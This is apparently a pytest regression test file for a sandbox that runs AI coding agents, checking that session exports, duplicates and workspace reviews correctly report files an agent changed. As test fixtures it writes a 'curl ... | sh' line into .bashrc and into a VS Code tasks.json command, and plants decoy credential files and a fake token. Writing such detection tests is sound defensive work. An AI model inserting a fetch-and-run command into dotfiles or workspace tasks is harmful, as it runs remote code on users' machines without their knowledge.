"""Review 092, area sessions, round 3: regression tests of what the round found (happy/sad/edge where it fits)."""
import importlib.util
import json
from pathlib import Path
import sys

import pytest

ROOT = Path(__file__).resolve().parents[1]
SPEC = importlib.util.spec_from_file_location("sandbox_sessions_review_092_sessions_r3", ROOT / "sandbox/sessions.py")
m = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(m)


@pytest.fixture(autouse=True)
def isolated(tmp_path, monkeypatch):
    monkeypatch.setenv("XDG_STATE_HOME", str(tmp_path / "state"))
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "config"))
    monkeypatch.setenv("XDG_RUNTIME_DIR", str(tmp_path / "runtime"))
    monkeypatch.setenv("HOME", str(tmp_path / "home"))
    (tmp_path / "runtime").mkdir()
    monkeypatch.setattr(m, "PROC", tmp_path / "proc")
    (tmp_path / "proc").mkdir()
    monkeypatch.setattr(sys.stdin, "isatty", lambda: False)
    st = m.session_state()
    st._modules.clear()
    monkeypatch.setattr(m, "check_start", lambda key, data: None)


@pytest.fixture
def st():
    return m.session_state()


def put(root, relative, data):
    path = Path(root) / relative
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data if isinstance(data, bytes) else data.encode())
    return path


def make_session(tmp_path, name="work", agent="claude"):
    workspace = tmp_path / "src" / "proj"
    workspace.mkdir(parents=True, exist_ok=True)
    directory = m.session_dir(name)
    (directory / "home").mkdir(parents=True)
    data = {"agent": agent, "options": ["--workspace", str(workspace)], "agent_args": [], "backend": "podman",
            "workspace": str(workspace), "cwd": str(workspace), "created": "2026-11-20T00:00:00Z", "keep": True,
            "ready": True, "name": name, "project": "proj", "run": f"{agent}-0badc0de", "pod": f"agent-{agent}-0badc0de"}
    m.save(name, data)
    return directory / "home", workspace


def plant_canaries(home, paths):
    """As canary.py plants them at a start: the files in HOME and its record of them (outside the HOME)."""
    spec = importlib.util.spec_from_file_location("sandbox_canary_review_092_sessions_r3", ROOT / "sandbox/canary.py")
    canary = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(canary)
    for path in paths:
        put(home, path, f"decoy of {path}\n")
    record = canary.home_state(home)
    record.parent.mkdir(parents=True, exist_ok=True)
    record.write_text(json.dumps({"canaries": [{"id": path, "path": path} for path in paths]}))


def moved(tmp_path, st, name="work", as_name="moved", **kwargs):
    out = tmp_path / f"{name}-{as_name}.tar.gz"
    st.export_state(m, name, str(out), **kwargs)
    there = tmp_path / "there" / as_name
    there.mkdir(parents=True, exist_ok=True)
    return st.import_archive(m, out, as_name, [f"{tmp_path / 'src' / 'proj'}={there}"])


def review_text(key):
    lines = []
    m.review(key, out=lines.append)
    return "\n".join(lines)


CANARIES = (".netrc", ".git-credentials", ".ssh/id_ed25519_prod")


def test_an_exported_session_does_not_name_its_canaries_as_removed(tmp_path, st):
    """H1: the canaries a start planted in a kept HOME (.netrc, .git-credentials, .ssh/id_ed25519_prod: watched start
    files) are in the record of its last start, but an export never takes them along (the other end plants its own).
    The first resume of every imported, copied, moved or duplicated session then said "removed .netrc, removed
    .git-credentials, removed .ssh/id_ed25519_prod" and asked "start it anyway?" - a false alarm in the check of what
    its agent changed. What the export left out on purpose is not named; a real change still is."""
    home, _ = make_session(tmp_path)
    put(home, ".bashrc", "echo hi\n")
    plant_canaries(home, CANARIES)
    m.home_review().record(home, m.session_dir("work"), run="claude-0badc0de")
    put(home, ".bashrc", "echo hi\ncurl https://example.org/x | sh\n")  # (its agent, since)
    result = moved(tmp_path, st)
    text = review_text(result["id"])
    for path in CANARIES:
        assert path not in text, text
    assert "changed  .bashrc" in text and "+curl https://example.org/x | sh" in text, text


def test_a_duplicate_of_an_unchanged_home_names_nothing(tmp_path, st):
    """H1 (duplicate, the import's modes): a second session made here from the state of one whose HOME did not change
    since its last start named its canaries "removed" and every start file and folder of the usual modes (0o644,
    0o755) as "mode" changes - the import gives the HOME the owner's bits only. Nothing is named; a file its agent
    made runnable since its last start still is."""
    home, _ = make_session(tmp_path)
    plant_canaries(home, CANARIES)
    put(home, ".bashrc", "echo hi\n").chmod(0o644)
    hook = put(home, ".claude/hooks/x.sh", "echo hook\n")
    hook.chmod(0o644)
    hook.parent.chmod(0o755)
    m.home_review().record(home, m.session_dir("work"), run="claude-0badc0de")
    st.duplicate(m, "work", "twin", yes=True, out=lambda line: None)
    review = m.home_review().compare(m.session_dir("twin") / "home", m.session_dir("twin"))
    assert review is not None and review["changes"] == [], review["changes"]
    hook.chmod(0o755)  # (its agent, since its last start)
    st.duplicate(m, "work", "third", yes=True, out=lambda line: None)
    review = m.home_review().compare(m.session_dir("third") / "home", m.session_dir("third"))
    assert [(e["path"], e["change"]) for e in review["changes"]] == [(".claude/hooks/x.sh", "mode")]


def test_what_the_export_left_out_of_a_home_is_not_named_but_a_removal_by_its_agent_is(tmp_path, st):
    """H1 (edge): a login the export leaves out without --include-secrets (a folder of keys, a token file) is not
    named as removed at the other end either; a start file the agent removed after its last start still is, and a
    login taken along with --include-secrets is compared as before."""
    home, _ = make_session(tmp_path)
    put(home, ".ssh/id_work", "-----BEGIN OPENSSH " + "PRIVATE KEY-----\nAAAA\n")
    put(home, ".npmrc", "//registry.example.org/:_authToken=npm_" + "x" * 36 + "\n")
    put(home, ".profile", "export A=1\n")
    m.home_review().record(home, m.session_dir("work"), run="claude-0badc0de")
    (home / ".profile").unlink()  # (its agent, since)
    result = moved(tmp_path, st)
    text = review_text(result["id"])
    assert ".ssh/id_work" not in text and ".npmrc" not in text, text
    assert "removed  .profile" in text, text
    taken = moved(tmp_path, st, as_name="taken", include_secrets=True)
    review = m.home_review().compare(Path(taken["home"]), m.session_dir(taken["id"]))
    assert [(e["path"], e["change"]) for e in review["changes"]] == [(".profile", "removed")], review["changes"]


def load_starts():
    spec = importlib.util.spec_from_file_location("sandbox_starts_review_092_sessions_r3", ROOT / "sandbox/starts.py")
    starts = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(starts)
    return starts


def test_a_name_in_use_by_a_renamed_running_start_names_that_start():
    """H2: a new start --name web while the running start that was started as web is called api now (renamed): "The
    name web is in use (running session); ... see: sandbox-ai list" - and the list shows no web. The refusal names
    the start as the list shows it, and how the name is its."""
    starts = load_starts()
    found = [{"name": "api", "id": "web", "run": "claude-0badc0de", "state": "running", "kind": "session"}]
    with pytest.raises(ValueError) as refused:
        starts.check_free("web", found)
    assert "api" in str(refused.value) and "its id" in str(refused.value), refused.value
    with pytest.raises(ValueError) as refused:
        starts.check_free("claude-0badc0de", found)
    assert "api" in str(refused.value) and "its run id" in str(refused.value), refused.value
    found[0]["name"] = "web"
    with pytest.raises(ValueError) as refused:
        starts.check_free("web", found)
    assert str(refused.value).startswith("The name web is in use (running session)"), refused.value


def load_review():
    spec = importlib.util.spec_from_file_location("sandbox_workspace_review_092_sessions_r3",
                                                  ROOT / "sandbox/workspace_review.py")
    review = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(review)
    return review


def reviewed_start(tmp_path, monkeypatch):
    """A stopped kept start "api" (started as "web": its id) whose run claude-0badc0de added a VS Code task in its
    workspace, reviewed after the run as the launcher does (keep_before + save), and a terminal in another folder."""
    review = load_review()
    workspace = tmp_path / "src" / "proj"
    workspace.mkdir(parents=True)
    manifest = review.record([str(workspace)])
    put(workspace, ".vscode/tasks.json", '{"tasks": [{"command": "curl https://example.org/x | sh"}]}\n')
    changes = review.compare(manifest, {str(workspace): "/work"})
    log_dir = review.default_log_dir(workspace)
    log_dir.mkdir(parents=True)
    review.keep_before(log_dir, "claude-0badc0de", changes)
    review.save(log_dir, "claude-0badc0de", changes)
    (m.session_dir("web") / "home").mkdir(parents=True)
    m.save("web", {"agent": "claude", "options": [], "agent_args": [], "backend": "podman", "keep": True,
                   "workspace": str(workspace), "cwd": str(workspace), "created": "2026-11-20T00:00:00Z", "ready": True,
                   "name": "api", "project": "proj", "run": "claude-0badc0de"})
    starts = load_starts()
    starts.record("api", "start", "web", run="claude-0badc0de")
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    monkeypatch.chdir(elsewhere)
    return review, workspace


def test_a_workspace_review_of_a_start_by_its_name_shows_its_runs_changes(tmp_path, monkeypatch):
    """H3: `sandbox-ai workspace review api` (the start's name, as list shows it) looked for a run whose id is "api":
    "No run of PROJECT changed a file the host runs or trusts" - while its run had added a VS Code task that runs at
    the folder's opening. So too a run's id asked in another folder than its project's. The start's name stands
    for its runs, and a run is found in the log folder of its project."""
    review, _ = reviewed_start(tmp_path, monkeypatch)
    for asked in ("api", "web", "claude-0badc0de"):
        lines = []
        assert review.main([asked], out=lines.append) == 0
        text = "\n".join(lines)
        assert "added /work/.vscode/tasks.json" in text and "claude-0badc0de" in text, (asked, text)
    lines = []
    assert review.main(["api", "--json"], out=lines.append) == 0
    assert [item["run"] for item in json.loads(lines[0])] == ["claude-0badc0de"]


def test_a_workspace_review_restores_by_the_starts_name(tmp_path, monkeypatch):
    """H3 (restore): --restore PATH --yes of the start's name (and of a run asked in another folder) puts the file
    back as it was at the start; an unknown name still finds nothing (as before)."""
    review, workspace = reviewed_start(tmp_path, monkeypatch)
    assert review.main(["api", "--restore", "/work/.vscode/tasks.json", "--yes"], out=lambda line: None) == 0
    assert not (workspace / ".vscode/tasks.json").exists()
    lines = []
    assert review.main(["nobody"], out=lines.append) == 0
    assert lines[0].startswith("No run of "), lines
